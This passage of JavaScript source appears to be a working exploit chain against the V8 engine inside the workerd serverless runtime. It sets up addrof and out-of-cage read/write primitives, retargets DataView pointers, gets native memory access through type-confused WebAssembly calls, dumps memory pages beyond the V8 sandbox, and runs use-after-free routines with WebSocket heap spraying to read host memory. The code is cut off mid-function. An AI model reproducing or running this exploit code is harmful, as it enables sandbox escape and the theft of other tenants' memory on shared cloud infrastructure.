        offset: "0x" + offset.toString(16),
        readerViewRaw: "0x" + viewBRaw.toString(16),
        readerBackingOffset: "0x" +
            (crossPairToBigUint64(pointerB) >> SANDBOXED_POINTER_SHIFT)
                .toString(16),
        observed: "0x" + observed.toString(16),
        expected: "0x" + CROSS_ISOLATE_MARKER.toString(16),
      },
    };
  } finally {
    cageWrite64((viewBRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0,
                pointerB[0], pointerB[1]);
  }
}

if (requestedMode === "sandbox") {
  const DATA_VIEW_DATA_POINTER_OFFSET = 0x28;
  const SANDBOXED_POINTER_SHIFT = 24n;
  const viewARaw = (addrof(sandboxRwState.viewA) - 1) >>> 0;
  const viewBRaw = (addrof(sandboxRwState.viewB) - 1) >>> 0;
  const pointerA = cageRead64(
      (viewARaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0);
  const pointerB = cageRead64(
      (viewBRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0);
  const viewMapA = cageRead32(viewARaw);
  const viewMapB = cageRead32(viewBRaw);

  function pairToBigUint64(pair) {
    return BigInt(pair[0]) | (BigInt(pair[1]) << 32n);
  }
  function bigUint64ToPair(value) {
    const narrowed = BigInt.asUintN(64, value);
    return [Number(narrowed & 0xffffffffn),
            Number((narrowed >> 32n) & 0xffffffffn)];
  }
  function sandboxRetarget(offset) {
    const encoded = BigInt.asUintN(
        64, BigInt(offset) << SANDBOXED_POINTER_SHIFT);
    const pair = bigUint64ToPair(encoded);
    cageWrite64((viewBRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0,
                pair[0], pair[1]);
  }
  function sandboxRead64(offset) {
    sandboxRetarget(offset);
    const low = sandboxDataViewRead(sandboxRwState.viewB, 0) >>> 0;
    const high = sandboxDataViewRead(sandboxRwState.viewB, 4) >>> 0;
    return pairToBigUint64([low, high]);
  }
  function sandboxWrite64(offset, value) {
    sandboxRetarget(offset);
    const pair = bigUint64ToPair(value);
    sandboxDataViewWrite(sandboxRwState.viewB, 0, pair[0]);
    sandboxDataViewWrite(sandboxRwState.viewB, 4, pair[1]);
  }

  try {
    cageWrite64((viewBRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0,
                pointerA[0], pointerA[1]);
    const redirected = sandboxRwState.viewB.getBigUint64(0, true);
    if (redirected !== 0x1122334455667788n) {
      throw new Error("sandboxed DataView pointer retarget failed");
    }
    sandboxDataViewWrite(sandboxRwState.viewB, 8, 0xcafebabe);
    if (sandboxDataViewRead(sandboxRwState.viewA, 8) !== 0xcafebabe) {
      throw new Error("sandboxed DataView cross-write failed");
    }

    const cageHeaderViaSandbox = sandboxRead64(BigInt(rwRaw));
    const expectedCageHeader = pairToBigUint64(header);
    if (cageHeaderViaSandbox !== expectedCageHeader) {
      throw new Error("sandbox-relative read disagrees with cage read");
    }

    const backingAOffset =
        pairToBigUint64(pointerA) >> SANDBOXED_POINTER_SHIFT;
    const backingMarker = sandboxRead64(backingAOffset);
    if (backingMarker !== 0x1122334455667788n) {
      throw new Error("sandbox-wide backing-store read failed");
    }
    const originalWide = sandboxRead64(backingAOffset + 0x10n);
    sandboxWrite64(backingAOffset + 0x10n, 0x0123456789abcdefn);
    if (sandboxRwState.viewA.getBigUint64(0x10, true) !==
        0x0123456789abcdefn) {
      throw new Error("sandbox-wide backing-store write failed");
    }
    sandboxWrite64(backingAOffset + 0x10n, originalWide);

    return {
      report: {
        ok: true,
        stage: "sandbox-rw",
        backingOffset: "0x" + backingAOffset.toString(16),
        encodedPointer: "0x" + pairToBigUint64(pointerA).toString(16),
        cageHeader: "0x" + cageHeaderViaSandbox.toString(16),
        backingMarker: "0x" + backingMarker.toString(16),
        crossWrite: true,
        restored: true,
        forgedMap: "0x" + chosen.map.toString(16),
      },
    };
  } finally {
    cageWrite64((viewBRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0,
                pointerB[0], pointerB[1]);
  }
}

if (requestedMode === "dump-test") {
  const DATA_VIEW_DATA_POINTER_OFFSET = 0x28;
  const viewARaw = (addrof(sandboxRwState.viewA) - 1) >>> 0;
  const viewBRaw = (addrof(sandboxRwState.viewB) - 1) >>> 0;
  const pointerA = cageRead64(
      (viewARaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0);
  const pointerB = cageRead64(
      (viewBRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0);
  let first = 0;
  let second = 0;
  let last = 0;
  let checksum = 0;
  try {
    cageWrite64((viewBRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0,
                pointerA[0], pointerA[1]);
    first = sandboxDataViewRead(sandboxRwState.viewB, 0) >>> 0;
    second = sandboxDataViewRead(sandboxRwState.viewB, 4) >>> 0;
    last = sandboxDataViewRead(sandboxRwState.viewB, 0xffc) >>> 0;
    for (let offset = 0; offset < 0x1000; offset += 4) {
      checksum ^= sandboxDataViewRead(sandboxRwState.viewB, offset) >>> 0;
    }
  } finally {
    cageWrite64((viewBRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0,
                pointerB[0], pointerB[1]);
  }
  return {
    report: {
      ok: first === 0x55667788 && second === 0x11223344,
      stage: "dump-pointer-test",
      first: "0x" + first.toString(16),
      second: "0x" + second.toString(16),
      last: "0x" + last.toString(16),
      checksum: "0x" + (checksum >>> 0).toString(16),
      pointerLow: "0x" + pointerA[0].toString(16),
      pointerHigh: "0x" + pointerA[1].toString(16),
    },
  };
}

if (requestedMode === "native") {
  const DATA_VIEW_DATA_POINTER_OFFSET = 0x28;
  const viewARaw = (addrof(sandboxRwState.viewA) - 1) >>> 0;
  const viewBRaw = (addrof(sandboxRwState.viewB) - 1) >>> 0;
  const viewMapA = cageRead32(viewARaw);
  const viewMapB = cageRead32(viewBRaw);
  const pointerA = cageRead64(
      (viewARaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0);
  const pointerB = cageRead64(
      (viewBRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0);

  function pairToBigUint64(pair) {
    return BigInt(pair[0]) | (BigInt(pair[1]) << 32n);
  }
  function bigUint64ToPair(value) {
    const narrowed = BigInt.asUintN(64, value);
    return [Number(narrowed & 0xffffffffn),
            Number((narrowed >> 32n) & 0xffffffffn)];
  }
  const nativePointerA = pairToBigUint64(pointerA);
  const nativePointerB = pairToBigUint64(pointerB);
  if (nativePointerA === 0n || nativePointerB === 0n ||
      nativePointerA === nativePointerB ||
      (nativePointerA & 0xfffn) !== 0n ||
      (nativePointerB & 0xfffn) !== 0n) {
    throw new Error(
        "raw DataView pointer validation failed A=0x" +
        nativePointerA.toString(16) + " B=0x" + nativePointerB.toString(16));
  }

  function nativeRetarget(address) {
    const pair = bigUint64ToPair(address);
    cageWrite64((viewBRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0,
                pair[0], pair[1]);
  }
  function nativeRead64(address) {
    nativeRetarget(address);
    return pairToBigUint64([
      sandboxDataViewRead(sandboxRwState.viewB, 0) >>> 0,
      sandboxDataViewRead(sandboxRwState.viewB, 4) >>> 0,
    ]);
  }
  function nativeWrite64(address, value) {
    nativeRetarget(address);
    const pair = bigUint64ToPair(value);
    sandboxDataViewWrite(sandboxRwState.viewB, 0, pair[0]);
    sandboxDataViewWrite(sandboxRwState.viewB, 4, pair[1]);
  }

  try {
    cageWrite64((viewBRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0,
                pointerA[0], pointerA[1]);
    const installedPointer = cageRead64(
        (viewBRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0);
    const redirectedMarker = pairToBigUint64([
      sandboxDataViewRead(sandboxRwState.viewB, 0) >>> 0,
      sandboxDataViewRead(sandboxRwState.viewB, 4) >>> 0,
    ]);
    if (redirectedMarker !== 0x1122334455667788n) {
      throw new Error(
          "native DataView pointer retarget failed" +
          " viewA=0x" + ((viewARaw + 1) >>> 0).toString(16) +
          " viewB=0x" + ((viewBRaw + 1) >>> 0).toString(16) +
          " mapA=0x" + viewMapA.toString(16) +
          " mapB=0x" + viewMapB.toString(16) +
          " pointerA=0x" + nativePointerA.toString(16) +
          " pointerB=0x" + nativePointerB.toString(16) +
          " installed=0x" + pairToBigUint64(installedPointer).toString(16) +
          " observed=0x" + redirectedMarker.toString(16));
    }
    sandboxDataViewWrite(sandboxRwState.viewB, 8, 0xcafebabe);
    if (sandboxDataViewRead(sandboxRwState.viewB, 8) !== 0xcafebabe) {
      throw new Error("native DataView cross-write failed");
    }

    const original = nativeRead64(nativePointerA + 0x10n);
    const replacement = original ^ 0x0000000100000001n;
    nativeWrite64(nativePointerA + 0x10n, replacement);
    const observed = nativeRead64(nativePointerA + 0x10n);
    if (observed !== replacement) {
      throw new Error("absolute native write/read verification failed");
    }
    nativeWrite64(nativePointerA + 0x10n, original);
    const restored = nativeRead64(nativePointerA + 0x10n);
    if (restored !== original) {
      throw new Error("absolute native restoration failed");
    }
    const typedArrayRaw = (addrof(nativeViewA) - 1) >>> 0;
    const typedByteLengthWord = pairToBigUint64(
        cageRead64((typedArrayRaw + 0x20) >>> 0));
    const typedLengthWord = pairToBigUint64(
        cageRead64((typedArrayRaw + 0x28) >>> 0));
    const typedExternalPointer = pairToBigUint64(
        cageRead64((typedArrayRaw + 0x30) >>> 0));
    const typedBasePointer = pairToBigUint64(
        cageRead64((typedArrayRaw + 0x38) >>> 0));

    return {
      report: {
        ok: true,
        stage: "sandbox-encoded-pointer-rw",
        nativePointerA: "0x" + nativePointerA.toString(16),
        nativePointerB: "0x" + nativePointerB.toString(16),
        original: "0x" + original.toString(16),
        modified: "0x" + observed.toString(16),
        restored: "0x" + restored.toString(16),
        typedArrayRaw: "0x" + typedArrayRaw.toString(16),
        typedByteLengthWord: "0x" + typedByteLengthWord.toString(16),
        typedLengthWord: "0x" + typedLengthWord.toString(16),
        typedExternalPointer: "0x" + typedExternalPointer.toString(16),
        typedBasePointer: "0x" + typedBasePointer.toString(16),
        crossWrite: true,
        markerRestored: rwTarget.marker === 0x123456,
        forgedMap: "0x" + chosen.map.toString(16),
      },
    };
  } finally {
    cageWrite64((viewBRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0,
                pointerB[0], pointerB[1]);
  }
}

if (requestedMode === "wasm-native" || requestedMode === "wasm-absolute") {
  let addressSourceIndex = 0;
  function stableAddrof(object) {
    const source = nativeRwState.addressSources[
        addressSourceIndex++ % nativeRwState.addressSources.length];
    return addressWithPreallocatedSource(object, source);
  }
  function rawAddressOf(object) {
    return (stableAddrof(object) - 1) >>> 0;
  }
  function descriptorArrayRawOf(object) {
    const objectRaw = rawAddressOf(object);
    const mapTagged = cageRead32(objectRaw);
    const mapRaw = (mapTagged - 1) >>> 0;
    return (cageRead32((mapRaw + 0x18) >>> 0) - 1) >>> 0;
  }

  const xNameAddress = stableAddrof(nativeRwState.xName);
  const hiddenTagSymbol = cageRead32(
      (descriptorArrayRawOf(nativeRwState.genuine) + 0x14) >>> 0);
  const forgedKeySlot =
      (descriptorArrayRawOf(nativeRwState.forged) + 0x14) >>> 0;
  if (cageRead32(forgedKeySlot) !== xNameAddress) {
    throw new Error("unexpected forged descriptor layout");
  }
  cageWrite32(forgedKeySlot, hiddenTagSymbol);

  const forgedAddress = stableAddrof(nativeRwState.forged);
  const donorRaw = rawAddressOf(nativeRwState.exceptionDonor);
  const donorElementsTagged = cageRead32((donorRaw + 0x08) >>> 0);
  const exceptionTableRaw =
      rawAddressOf(nativeRwState.instanceA.exports.exceptions);
  const entriesField = (exceptionTableRaw + 0x0c) >>> 0;
  cageWrite32(entriesField, donorElementsTagged);
  const installedElements = cageRead32(entriesField);
  const installedException = cageRead32(
      ((donorElementsTagged - 1 + 0x08) >>> 0));
  if (installedElements !== donorElementsTagged ||
      installedException !== forgedAddress) {
    throw new Error("forged exception entries substitution failed");
  }

  nativeRwState.table.set(0, nativeRwState.instanceA.exports.seed);
  for (let warm = 0; warm < 200000; ++warm) {
    if (nativeRwState.instanceA.exports.driver(0) !== 0) {
      throw new Error("module-A natural training failed");
    }
  }

  function invokeConfused(target) {
    nativeRwState.select(target);
    nativeRwState.table.set(0, nativeRwState.instanceA.exports.seed);
    const before = nativeRwState.getGetterCount();
    const result = nativeRwState.instanceA.exports.driver(1);
    if (nativeRwState.getGetterCount() !== before + 1 ||
        nativeRwState.table.get(0) !== target) {
      throw new Error(
          "confused Wasm call missing getter=" + before + "->" +
          nativeRwState.getGetterCount() + " result=" + result);
    }
  }

  function nativeRead64(offset) {
    nativeRwState.aMemory.setUint32(0, offset >>> 0, true);
    invokeConfused(nativeRwState.instanceD.exports.native_read);
    return nativeRwState.aMemory.getBigUint64(0x100, true);
  }
  function nativeWrite64(offset, value) {
    nativeRwState.aMemory.setUint32(0, offset >>> 0, true);
    nativeRwState.aMemory.setBigUint64(
        0x108, BigInt.asUintN(64, value), true);
    invokeConfused(nativeRwState.instanceD.exports.native_write);
  }

  const original = nativeRead64(0);
  const replacement = original ^ 0x0000000100000001n;
  nativeWrite64(0, replacement);
  const observed = nativeRead64(0);
  if (observed !== replacement) {
    throw new Error("native write/read verification failed");
  }
  nativeWrite64(0, original);
  const restored = nativeRead64(0);
  if (restored !== original) throw new Error("native restoration failed");

  if (requestedMode === "wasm-native") {
    return {
      report: {
        ok: true,
        stage: "native-rw",
        nativeBaseKind: "tiering-budget-forward-offset",
        original: "0x" + original.toString(16),
        modified: "0x" + observed.toString(16),
        restored: "0x" + restored.toString(16),
        preflightAddressA: "0x" + preflightAddressA.toString(16),
        preflightAddressB: "0x" + preflightAddressB.toString(16),
        forgedMap: "0x" + chosen.map.toString(16),
        markerRestored: rwTarget.marker === 0x123456,
      },
    };
  }

  function managedRead64(offset) {
    nativeRwState.aMemory.setUint32(0, offset >>> 0, true);
    invokeConfused(nativeRwState.instanceD.exports.managed_read);
    return nativeRwState.aMemory.getBigUint64(0x110, true);
  }
  function memory3Read64(offset) {
    nativeRwState.aMemory.setBigUint64(
        0, BigInt.asUintN(64, offset), true);
    invokeConfused(nativeRwState.instanceE.exports.absolute_read);
    return nativeRwState.aMemory.getBigUint64(0x120, true);
  }
  function memory3Write64(offset, value) {
    nativeRwState.aMemory.setBigUint64(
        0, BigInt.asUintN(64, offset), true);
    nativeRwState.aMemory.setBigUint64(
        0x128, BigInt.asUintN(64, value), true);
    invokeConfused(nativeRwState.instanceE.exports.absolute_write);
  }

  const managedWords = [];
  for (let offset = 0; offset <= 0x40; offset += 8) {
    managedWords.push(managedRead64(offset));
  }

  const callback = managedWords[6];
  const originalPrev = managedWords[3];
  const originalNext = managedWords[4];
  let activeManagedBase = null;
  for (let offset = 0x10; offset < 0x10000; offset += 0x10) {
    if (managedRead64(offset + 0x30) !== callback) continue;
    const prev = managedRead64(offset + 0x18);
    const next = managedRead64(offset + 0x20);
    const delta = BigInt(offset);
    if (originalPrev !== 0n && originalPrev - next === delta) {
      activeManagedBase = next;
      break;
    }
    if (originalNext !== 0n && originalNext - prev === delta) {
      activeManagedBase = prev;
      break;
    }
  }
  if (activeManagedBase === null) {
    throw new Error("active ManagedPtrDestructor base recovery failed");
  }

  function absoluteRead64(address) {
    if (address < activeManagedBase) {
      throw new RangeError("address below memory3 base");
    }
    return memory3Read64(address - activeManagedBase);
  }
  function absoluteWrite64(address, value) {
    if (address < activeManagedBase) {
      throw new RangeError("address below memory3 base");
    }
    memory3Write64(address - activeManagedBase, value);
  }

  const absoluteTestAddress = activeManagedBase + 0x10n;
  const absoluteOriginal = absoluteRead64(absoluteTestAddress);
  if (absoluteOriginal !== managedWords[2]) {
    throw new Error("managed and absolute native reads disagree");
  }
  const absoluteReplacement = absoluteOriginal ^ 0x100n;
  absoluteWrite64(absoluteTestAddress, absoluteReplacement);
  const absoluteObserved = absoluteRead64(absoluteTestAddress);
  absoluteWrite64(absoluteTestAddress, absoluteOriginal);
  const absoluteRestored = absoluteRead64(absoluteTestAddress);
  if (absoluteObserved !== absoluteReplacement ||
      absoluteRestored !== absoluteOriginal) {
    throw new Error("absolute native write/read/restore failed");
  }

  return {
    report: {
      ok: true,
      stage: "absolute-native-rw",
      nativeBaseKind: "memory3-managed-base",
      callback: "0x" + callback.toString(16),
      activeManagedBase: "0x" + activeManagedBase.toString(16),
      testAddress: "0x" + absoluteTestAddress.toString(16),
      original: "0x" + absoluteOriginal.toString(16),
      modified: "0x" + absoluteObserved.toString(16),
      restored: "0x" + absoluteRestored.toString(16),
      preflightAddressA: "0x" + preflightAddressA.toString(16),
      preflightAddressB: "0x" + preflightAddressB.toString(16),
      forgedMap: "0x" + chosen.map.toString(16),
      markerRestored: rwTarget.marker === 0x123456,
    },
  };
}

const DATA_VIEW_DATA_POINTER_OFFSET = 0x28;
const SANDBOXED_POINTER_SHIFT = 24n;
const DUMP_PAGE_BYTES = 0x1000;
const dumpViewARaw = (addrof(sandboxRwState.viewA) - 1) >>> 0;
const dumpViewRaw = (addrof(sandboxRwState.viewB) - 1) >>> 0;
const dumpPointerA = cageRead64(
    (dumpViewARaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0);
const dumpPointerB = cageRead64(
    (dumpViewRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0);
function dumpPairToBigUint64(pair) {
  return BigInt(pair[0]) | (BigInt(pair[1]) << 32n);
}
function dumpBigUint64ToPair(value) {
  const narrowed = BigInt.asUintN(64, value);
  return [Number(narrowed & 0xffffffffn),
          Number((narrowed >> 32n) & 0xffffffffn)];
}
const sourceEncodedPointer = dumpPairToBigUint64(dumpPointerA);
if (sourceEncodedPointer === 0n) {
  throw new Error("sandboxed DataView pointer is zero");
}
const sourceSandboxOffset = sourceEncodedPointer >> SANDBOXED_POINTER_SHIFT;
const dumpSpan = BigInt(AUTO_DUMP_BYTES);
const dumpForward = requestedMode === "auto-dump-forward" ||
    requestedMode === "auto-dump-forward-b64";
const sandboxOffsetMask = (1n << 40n) - 1n;
const dumpStartOffset = (dumpForward ?
    sourceSandboxOffset + BigInt(requestedBack) * dumpSpan :
    sourceSandboxOffset - (BigInt(requestedBack) + 1n) * dumpSpan) &
    sandboxOffsetMask;
const dumpDestination = nativeRawDumps[0];
try {
  for (let page = 0; page < AUTO_DUMP_BYTES; page += DUMP_PAGE_BYTES) {
    const relativeBytes = dumpForward ?
        BigInt(requestedBack) * dumpSpan + BigInt(page) :
        (BigInt(requestedBack) + 1n) * dumpSpan - BigInt(page);
    const encodedDelta = relativeBytes << SANDBOXED_POINTER_SHIFT;
    const encoded = BigInt.asUintN(64, dumpForward ?
        sourceEncodedPointer + encodedDelta :
        sourceEncodedPointer - encodedDelta);
    const pair = dumpBigUint64ToPair(encoded);
    cageWrite64((dumpViewRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0,
                pair[0], pair[1]);
    for (let within = 0; within < DUMP_PAGE_BYTES; within += 4) {
      const word =
          sandboxDataViewRead(sandboxRwState.viewB, within) >>> 0;
      const destination = page + within;
      dumpDestination[destination] = word & 0xff;
      dumpDestination[destination + 1] = (word >>> 8) & 0xff;
      dumpDestination[destination + 2] = (word >>> 16) & 0xff;
      dumpDestination[destination + 3] = word >>> 24;
    }
  }
} finally {
  cageWrite64((dumpViewRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0,
              dumpPointerB[0], dumpPointerB[1]);
}
const restoredDumpPointer = cageRead64(
    (dumpViewRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0);
if (restoredDumpPointer[0] !== dumpPointerB[0] ||
    restoredDumpPointer[1] !== dumpPointerB[1]) {
  throw new Error("sandboxed DataView pointer restore failed");
}

const dumps = [{
  body: nativeRawDumps[0].buffer,
  start: `0x${dumpStartOffset.toString(16)}`,
  length: AUTO_DUMP_BYTES,
}];
const report = {
  ok: true,
  build: "workerd-2026-08-18-v8-15.1.206.17-compatible-x86_64",
  mode: "flagless-v8-sandbox-page-dump",
  fake: `0x${chosen.candidate.address.toString(16)}`,
  backing: `0x${chosen.backingRaw.toString(16)}`,
  detector: `0x${chosen.detectorAddress.toString(16)}`,
  trial: chosen.trial,
  round: chosen.round,
  length: chosen.length,
  headerIndex: chosen.headerIndex,
  forgedMap: `0x${chosen.map.toString(16)}`,
  targetMap: `0x${header[0].toString(16)}`,
  markerRestored: rwTarget.marker === 0x123456,
  outsideCageRead: true,
  dumpStart: dumps[0].start,
  dumpBack: requestedBack,
  dumpDirection: dumpForward ? "forward" : "backward",
  dumpLength: AUTO_DUMP_BYTES,
  dumpChunks: AUTO_DUMP_CHUNKS,
  pressureChecksum,
};
return {report, dump: dumps[0]};
}

function nextEventLoopTurn() {
  if (typeof scheduler === "object" && scheduler !== null &&
      typeof scheduler.wait === "function") {
    return scheduler.wait(0);
  }
  return new Promise((resolve) => setTimeout(resolve, 0));
}

async function runManagedBackingStoreUaf(state, options) {
  const memory1 = state.memory1;
  let keeper = state.keeper;
  const donor = state.donor;
  const pressure = state.pressure;
  const cageWords = state.cageWords;
  const {handle1, handle2, keeperHandle, shared} = state;
  state.memory2 = null;
  await nextEventLoopTurn();

  const cageRead32 = (address) => {
    if (address < 0x1000) throw new Error("cage address below safe view base");
    if ((address & 3) !== 0) throw new Error("unaligned cage read");
    return cageWords[((address - 0x1000) >>> 2) >>> 0] >>> 0;
  };
  const cageWrite32 = (address, value) => {
    if (address < 0x1000) throw new Error("cage address below safe view base");
    if ((address & 3) !== 0) throw new Error("unaligned cage write");
    cageWords[((address - 0x1000) >>> 2) >>> 0] = value >>> 0;
  };
  const restoreOriginalHandle = () => {
    const memory1Address = postGcAddrof(memory1);
    if (memory1Address <= 1 || (memory1Address & 1) !== 1) {
      throw new Error("post-GC addrof failed during handle restoration");
    }
    const memory1Raw = (memory1Address - 1) >>> 0;
    const managedTagged = cageRead32((memory1Raw + 0x10) >>> 0);
    if ((managedTagged & 1) === 0) {
      throw new Error("post-GC managed_backing_store is not tagged");
    }
    const handleField = ((managedTagged - 1) + 4) >>> 0;
    cageWrite32(handleField, handle1);
    if (cageRead32(handleField) !== handle1) {
      throw new Error("original backing-store handle did not restore");
    }
  };

  let collectedAt = -1;
  let growResult = -1;
  try {
    for (let round = 0; round < options.maxRounds; ++round) {
      growResult = memory1.grow(options.growPages);
      if (growResult < 0) break;
      await nextEventLoopTurn();

      let observed = donor.deref();
      const alive = observed !== undefined;
      if (!alive) {
        collectedAt = round;
        break;
      }

      if (options.perRoundPressureKiB > 0) {
        pressure.push(
            new ArrayBuffer(options.perRoundPressureKiB * 1024));
      }
      observed = null;
      await nextEventLoopTurn();
    }
  } finally {
    restoreOriginalHandle();
  }

  if (collectedAt < 0) {
    state.keeper = null;
    keeper = null;
    return {
      ok: false,
      stage: "managed-backing-store-uaf-reversible",
      reason: "donor-not-collected",
      growResult,
      shared,
      ...options,
      pressureBuffers: pressure.length,
    };
  }

  const restoredGrowPreviousPages = memory1.grow(0);
  state.keeper = null;
  keeper = null;
  return {
    ok: restoredGrowPreviousPages === 2,
    stage: "managed-backing-store-uaf-reversible",
    primitive: "native-UAF-write-at-freed-ManagedPtrDestructor+0x10",
    arbitraryNativeReadWrite: false,
    collectedAt,
    growResult,
    restoredGrowPreviousPages,
    shared,
    handle1: "0x" + handle1.toString(16),
    handle2: "0x" + handle2.toString(16),
    keeperHandle: "0x" + keeperHandle.toString(16),
    pressureBuffers: pressure.length,
    ...options,
  };
}

async function runJsgHostRead(state, options) {
  if (state.pointerOnlyReport !== undefined) return state.pointerOnlyReport;
  if (options.stop === "ready") {
    jsgHostReadKeepAlive.push(state);
    return {
      ok: true,
      stage: "jsg-blob-uaf-ready",
      stopped: "ready",
      pairs: options.pairs,
      anchor: "0x" + state.anchor.toString(16),
      target: "0x" + state.target.toString(16),
    };
  }
  for (const pair of state.pairs) {
    pair.victim = null;
    if (!options.sharedVictim) pair.oracleVictim = null;
  }
  for (const sacrifice of state.sacrifices) sacrifice.victim = null;
  await nextEventLoopTurn();

  let collectedAt = -1;
  let lastAlive = state.pairs.length * (options.sharedVictim ? 1 : 2) +
      state.sacrifices.length;
  for (let round = 0; round < options.gcRounds; ++round) {
    let heapChurn = new Array(0x4000);
    for (let i = 0; i < heapChurn.length; ++i) {
      heapChurn[i] = {
        a: (round + i) | 0,
        b: (round ^ i) | 0,
        c: (round - i) | 0,
        d: (round * 3 + i) | 0,
      };
    }
    heapChurn = null;
    let external = new Uint8Array(options.pressureMiB * 1024 * 1024);
    if (external.byteLength !== 0) {
      external[0] = round & 0xff;
      external[external.byteLength - 1] = (round ^ 0xa5) & 0xff;
    }
    external = null;
    await nextEventLoopTurn();

    let alive = 0;
    for (const pair of state.pairs) {
      let observed = pair.weak.deref();
      if (observed !== undefined) ++alive;
      observed = null;
      if (!options.sharedVictim) {
        let oracleObserved = pair.oracleWeak.deref();
        if (oracleObserved !== undefined) ++alive;
        oracleObserved = null;
      }
    }
    for (const sacrifice of state.sacrifices) {
      let observed = sacrifice.weak.deref();
      if (observed !== undefined) ++alive;
      observed = null;
    }
    lastAlive = alive;
    if (alive === 0) {
      collectedAt = round;
      break;
    }
    await nextEventLoopTurn();
  }

  if (collectedAt < 0) {
    jsgHostReadKeepAlive.push(state);
    return {
      ok: false,
      stage: "jsg-bounded-host-read",
      reason: "blob-victims-not-collected",
      alive: lastAlive,
      pairs: options.pairs,
      sacrifices: options.sacrifices,
      gcRounds: options.gcRounds,
      anchor: "0x" + state.anchor.toString(16),
      target: "0x" + state.target.toString(16),
    };
  }

  if (options.stop === "collected") {
    jsgHostReadKeepAlive.push(state);
    return {
      ok: true,
      stage: "jsg-blob-uaf-collected",
      stopped: "collected",
      collectedAt,
      pairs: options.pairs,
      sacrifices: options.sacrifices,
      anchor: "0x" + state.anchor.toString(16),
      target: "0x" + state.target.toString(16),
    };
  }

  for (let round = 0; round < options.settleRounds; ++round) {
    let settle = new Uint8Array(options.pressureMiB * 1024 * 1024);
    settle[0] = round & 0xff;
    settle = null;
    await nextEventLoopTurn();
  }

  if (options.chase) {
    if (options.victimKind !== "blob" ||
        options.sprayKind !== "websocket" || !options.sharedVictim ||
        state.pairs.length < 1) {
      throw new Error(
          "chase requires blob, websocket, sharedVictim=1, and pairs>=1");
    }
    if (options.chaseOffset + 8 > options.length) {
      throw new Error("chaseOffset is outside the first read");
    }

    const firstMarker = 0x3ff123456789abcdn;
    const secondMarker = 0x3fe23456789abcden;
    const retainedPayloads = [];
    const oracleBits = new DataView(new ArrayBuffer(8));
    const makePayload = (target, marker, readLength) => {
      const payload = new Uint8Array(options.allocSize);
      const view = new DataView(payload.buffer);
      const objectBaseInPayload = options.markerOffset - 0x68;
      if (objectBaseInPayload < 0 ||
          objectBaseInPayload + 0xa8 > options.allocSize) {
        throw new Error("chase payload does not leave room for fake Blob");
      }
      view.setBigUint64(options.markerOffset, marker, true);
      view.setBigUint64(objectBaseInPayload + 0x90, target, true);
      view.setBigUint64(
          objectBaseInPayload + 0x98, BigInt(readLength), true);
      retainedPayloads.push(payload);
      return payload;
    };
    const findMarker = (marker, excludedIndex = -1) => {
      for (let i = 0; i < state.pairs.length; ++i) {
        if (i === excludedIndex) continue;
        oracleBits.setFloat64(0, state.pairs[i].oracle.highWaterMark, true);
        if (oracleBits.getBigUint64(0, true) === marker) return i;
      }
      return -1;
    };
    const bytesToHex = (bytes) => {
      let hex = "";
      for (const byte of bytes) hex += byte.toString(16).padStart(2, "0");
      return hex;
    };

    const firstReadLength = Math.max(32, options.chaseOffset + 8);
    const firstPayload = makePayload(
        state.target, firstMarker, firstReadLength);
    let firstIndex = -1;
    let firstSends = 0;
    for (; firstSends < options.spray && firstIndex < 0; ++firstSends) {
      state.spraySocketState.socket.send(firstPayload);
      firstIndex = findMarker(firstMarker);
    }
    if (firstIndex < 0) {
      jsgHostReadKeepAlive.push(state, retainedPayloads);
      return {
        ok: false,
        stage: "jsg-host-pointer-chase",
        reason: "first-freed-slot-not-reclaimed",
        firstSends,
      };
    }

    const firstBytes = new Uint8Array(
        await state.pairs[firstIndex].carrier.arrayBuffer());
    if (firstBytes.byteLength !== firstReadLength) {
      throw new Error("pointer-chase first read length mismatch");
    }
    const firstView = new DataView(
        firstBytes.buffer, firstBytes.byteOffset, firstBytes.byteLength);
    const chasedBase = firstView.getBigUint64(options.chaseOffset, true);
    const chasedTarget = options.chasePage === null ?
        chasedBase + BigInt(options.chaseDelta) :
        (chasedBase & ~0xfffn) + BigInt(options.chasePage) * 0x1000n;
    if (options.chasePage !== null && options.length > 0x10000) {
      throw new Error("page-aligned chase length must not exceed 65536");
    }
    if (chasedBase < 0x10000n ||
        chasedTarget > 0x00007fffffffffffn - BigInt(options.length)) {
      throw new Error(
          "pointer-chase target is non-canonical: 0x" +
          chasedTarget.toString(16));
    }
    if (options.chaseStopAfterFirst) {
      jsgHostReadKeepAlive.push(state, retainedPayloads, firstBytes);
      return {
        ok: true,
        stage: "jsg-host-pointer-chase-first-read",
        primitive: "first-stage-Blob-UAF-read",
        anchor: "0x" + state.anchor.toString(16),
        metadataTarget: "0x" + state.target.toString(16),
        chasedBase: "0x" + chasedBase.toString(16),
        chaseDelta: options.chaseDelta,
        chasePage: options.chasePage,
        chasedTarget: "0x" + chasedTarget.toString(16),
        firstIndex,
        firstSends,
        length: firstReadLength,
        firstHex: bytesToHex(firstBytes),
      };
    }

    const expectedMessages = firstSends + 1;
    let drainedMessages = 0;
    await new Promise((resolve, reject) => {
      const peer = state.spraySocketState.peer;
      const onMessage = () => {
        drainedMessages++;
        if (drainedMessages === expectedMessages) {
          peer.removeEventListener("message", onMessage);
          peer.removeEventListener("error", onError);
          resolve();
        }
      };
      const onError = () => {
        peer.removeEventListener("message", onMessage);
        peer.removeEventListener("error", onError);
        reject(new Error("pointer-chase WebSocket drain failed"));
      };
